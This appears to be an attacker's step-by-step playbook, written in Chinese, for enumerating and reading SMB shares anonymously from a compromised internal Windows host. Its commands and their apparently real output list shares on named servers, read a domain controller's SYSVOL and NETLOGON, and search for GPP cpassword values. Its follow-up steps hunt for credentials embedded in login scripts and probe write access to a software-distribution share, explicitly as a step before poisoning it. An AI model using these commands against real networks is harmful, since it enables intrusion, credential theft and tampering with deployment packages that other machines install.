【场景】从内网 Windows 主机的命令马出发，零凭据枚举/读取 SMB 共享。

# ===== 步骤 1：列共享（匿名枚举） =====
net view \\SRVAPLIC03
# 回显（实测）：gestionFirewall  KLSHARE  pai  relevamiento

# ===== 步骤 2：读共享目录内容 =====
dir \\SRVAPLIC03\KLSHARE
# 回显（实测）：Packages  PkgInst  Updates    ← 软件分发面（杀软/客户端部署包）

dir \\SRVAPLIC03\relevamiento
# 回显（实测）：legales  seguridadinterna  …  ← 内部资料目录

# ===== 步骤 3：域控 SYSVOL / NETLOGON =====
net view \\SRVPDC01
dir  \\SRVPDC01\SYSVOL\<DOMAIN>\Policies
# 回显（实测）：各策略 GUID 目录 + scripts
dir /s /b \\SRVPDC01\SYSVOL\<DOMAIN>\Policies\*.xml
# 回显（实测）：仅 User\Preferences\Drives\Drives.xml（31B 级无凭据策略；未见 cpassword）
dir  \\SRVPDC01\NETLOGON
# 回显（实测）：登录脚本等

# ===== 步骤 4：对照组（证明哪些是"需认证"而非"可读"） =====
dir \\SRVAPLIC03\pai
dir \\SRVAPLIC03\gestionFirewall
dir \\SRVAPLIC03\C$
# 回显（实测）：Acceso denegado  ← 需认证，反向坐实步骤 2/3 的匿名可读

# ===== 后续挖掘（未在本轮落地，按需执行） =====
# GPP cpassword（本靶标未命中）：grep -Ri "cpassword" \\SRVPDC01\SYSVOL\<DOMAIN>\Policies
# 登录脚本内嵌凭据：type \\SRVPDC01\NETLOGON\<script>.bat / .vbs / .ps1
# 写权限探测（投毒前必做）：echo x > \\SRVAPLIC03\KLSHARE\.wtest && del \\SRVAPLIC03\KLSHARE\.wtest